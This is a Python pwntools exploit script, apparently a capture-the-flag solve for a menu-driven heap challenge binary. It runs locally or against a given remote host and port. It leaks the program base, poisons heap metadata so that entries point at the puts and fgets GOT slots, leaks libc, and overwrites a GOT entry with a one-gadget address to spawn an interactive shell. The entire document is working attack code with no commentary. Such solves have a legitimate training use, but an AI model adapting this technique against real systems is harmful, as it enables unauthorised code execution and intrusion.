from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    return p64(_data, endian)

chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _create(_idx):
    _sendline(b'Choice: ', b'1')
    _sendline(b'Enter level index: ', str(_idx).encode())

def _edit(_data):
    _sendline(b'Choice: ', b'2')
    _send(b'Enter level data: ', _data)

def _test():
    _sendline(b'Choice: ', b'3')

def _explore(_idx):
    _sendline(b'Choice: ', b'4')
    _sendline(b'Enter level index: ', str(_idx).encode())

def _reset():
    _sendline(b'Choice: ', b'5')

def _exit():
    _sendline(b'Choice: ', b'6')

def main():
    chall.recvuntil(b'welcome gift: ')
    exe.address = int(chall.recvline()[:-1], 16) - exe.sym['main']
    _create(0)
    _create(1)
    _explore(0)
    _create(0)
    _create(1)
    _edit(b'/bin/sh\x00' * 5 + p(0x71) + p(exe.got['puts'] - 0x20) + p(exe.got['fgets'] - 0x20))
    _reset()
    _reset()
    _create(2)
    _explore(1)
    _explore(0)
    _test()
    chall.recvuntil(b'Level data: ')
    libc.address = int.from_bytes(chall.recv(7), 'little') - 0x988f0
    log.info(f"Libc: {hex(libc.address)}")
    _reset()
    _reset()
    _explore(1)
    _explore(1)
    _edit(p(libc.address + 0xd511f) + b'\n')
    _exit()
    check()

if __name__ == "__main__":
    main()
